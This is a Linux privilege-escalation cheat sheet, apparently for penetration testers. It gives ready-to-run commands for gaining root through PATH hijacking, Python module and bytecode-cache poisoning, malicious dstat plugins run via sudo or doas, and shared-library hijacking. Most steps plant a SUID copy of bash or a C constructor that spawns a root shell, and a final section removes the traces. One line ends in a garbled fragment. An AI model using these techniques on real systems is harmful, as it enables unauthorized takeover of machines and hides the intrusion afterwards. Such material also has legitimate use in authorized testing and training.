# Linux privesc: PATH and library hijacking

## Find a program called by bare name
THE-PROGRAM is a SUID program, a script sudo -l allows, or one a root job runs.
strings THE-PROGRAM | less
ltrace THE-PROGRAM 2>&1 | grep -E 'system|exec|popen'
cat THE-SCRIPT-PATH
- [ ] A call such as system("service apache2 start"), or tar where /usr/bin/tar belongs
- [ ] An import in a Python script root runs: the Python section
- [ ] A library it cannot find: the shared library section

## PATH hijack
Mine, named for the program it calls, here service:
printf '#!/bin/bash\ncp /bin/bash /tmp/rootbash\nchmod +s /tmp/rootbash\n' > /tmp/service
chmod +x /tmp/service
export PATH=/tmp:$PATH
THE-PROGRAM
/tmp/rootbash -p
- [ ] Through sudo, secure_path resets PATH: my PATH reaches the program only when sudo -l shows no secure_path
- [ ] rootbash is mine, not root's: the program never called setuid(0), and sh dropped root before it ran mine
- [ ] No root from -p: /tmp is mounted nosuid, so the copy goes to /var/tmp instead

## A folder I can write in a root job's PATH
grep PATH /etc/crontab
find / -writable -type d 2>/dev/null | grep -vE '^/(proc|sys|dev|run)'
- [ ] A folder I can write that comes before the real program's: a script of the same name there, as above

## Python library hijack
Root runs a Python script: what it imports, and where Python looks, in order.
grep -E '^import|^from' THE-SCRIPT-PATH
python3 -c 'import sys; print("\n".join(sys.path))'
python3 -c 'import THE-MODULE; print(THE-MODULE.__file__)'
ls -la THE-MODULE-PATH
- [ ] The module's file writable: my line at its top
- [ ] The script's own folder writable: it comes first in sys.path, so my module of the same name goes there
- [ ] The module's folder writable but not the file: the original moved aside and mine put in its place
A module of the same name, in THE-FOLDER:
echo 'import os; os.system("cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash")' > THE-FOLDER/THE-MODULE.py
With SETENV in sudo -l, or PYTHONPATH in env_keep, the module in /dev/shm instead:
sudo PYTHONPATH=/dev/shm THE-ALLOWED-COMMAND
/tmp/rootbash -p

## Python bytecode cache poisoning
- [ ] A root-run script imports a module whose __pycache__ or cache file I can replace; use the exact interpreter the privileged command uses
python3 -c 'import importlib.util,sys; print(sys.version); print(importlib.util.MAGIC_NUMBER.hex()); print(importlib.util.cache_from_source("THE-MODULE-PATH"))'
ls -la THE-MODULE-PATH THE-CACHE-PATH
- [ ] The original cache saved if it exists; the module source left unchanged
cp -p THE-CACHE-PATH /dev/shm/THE-MODULE.pyc.original
cp THE-MODULE-PATH /dev/shm/THE-MODULE.py
- [ ] Add a harmless import-time marker first, or the root-shell line from the module section, to /dev/shm/THE-MODULE.py
On Python 3.7 or later with the same bytecode magic, an unchecked-hash cache avoids timestamp and source-size rejection:
python3 -c 'import py_compile; py_compile.compile("/dev/shm/THE-MODULE.py", cfile="/dev/shm/THE-MODULE.pyc", invalidation_mode=py_compile.PycInvalidationMode.UNCHECKED_HASH)'
- [ ] UNCHECKED_HASH writes header flags 3; CHECKED_HASH still validates the original source hash, while TIMESTAMP validates source mtime and size
cp /dev/shm/THE-MODULE.pyc THE-CACHE-PATH
sudo THE-ALLOWED-COMMAND
- [ ] A writable directory but a read-only cache can still permit rename replacement; preserve the original first
- [ ] Cache ignored: match MAGIC_NUMBER, implementation tag and optimization suffix from cache_from_source, and check whether the privileged command uses another interpreter
- [ ] On an older interpreter, reproduce the original cache's timestamp or hash metadata instead of assuming unchecked-hash support

## Privileged dstat plugins
- [ ] sudo -l or doas -l permits dstat as root; the classic external-plugin loader is different from pcp-dstat
sudo -l
doas -l
dstat --list
readlink -f "$(command -v dstat)"
strace -f -e trace=file dstat --list 2>&1 | grep -E 'dstat|\.py'
- [ ] The paths dstat --list and the open calls actually show: ~/.dstat, the binary's plugins directory, /usr/share/dstat or /usr/local/share/dstat may apply
ls -ld ~/.dstat /usr/share/dstat /usr/local/share/dstat THE-BINARY-DIRECTORY/plugins 2>/dev/null
- [ ] THE-PLUGIN-DIRECTORY is a confirmed writable search location, not merely a directory I created after the privileged command fixed HOME
cat > THE-PLUGIN-DIRECTORY/dstat_pwn.py <<'EOF'
import os
os.system("cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash")
EOF
sudo THE-ALLOWED-DSTAT --pwn 1 1
/tmp/rootbash -p
- [ ] Through doas, replace sudo with doas; plugin name dstat_pwn.py supplies the --pwn option
- [ ] Plugin not found: recheck the privileged HOME and search paths; pcp-dstat uses named metrics, not this Python-plugin technique

## Shared library hijack
ldd THE-PROGRAM
strace THE-PROGRAM 2>&1 | grep -iE 'open.*\.so.*(no such|ENOENT)'
readelf -d THE-PROGRAM | grep -iE 'rpath|runpath'
- [ ] A library not found, in a folder I can write: THE-FOLDER, and THE-LIBRARY is its name without .so
- [ ] An RPATH or RUNPATH that names a folder I can write: the same
cat > /tmp/lib.c <<'EOF'
#include <stdlib.h>
#include <unistd.h>
__attribute__((constructor)) static void pe(void) {
    setuid(0);
    setgid(0);
    system("/bin/bash -p");
}
EOF
gcc -shared -fPIC -o THE-FOLDER/THE-LIBRARY.so /tmp/lib.c
THE-PROGRAM
- [ ] LD_LIBRARY_PATH and LD_PRELOAD are ignored for a SUID program; through sudo with env_keep: :Pb sudo

## Afterwards
rm -f /tmp/rootbash /tmp/service /tmp/lib.c /dev/shm/THE-MODULE.py /dev/shm/THE-MODULE.pyc
rm -f THE-PLUGIN-DIRECTORY/dstat_pwn.py
- [ ] A moved module or library put back
- [ ] The original .pyc restored from /dev/shm/THE-MODULE.pyc.original, or a cache I created removed if none existed
- [ ] Payload copies, marker files, imported modules and privileged shells removed; no root job left pointing at my files
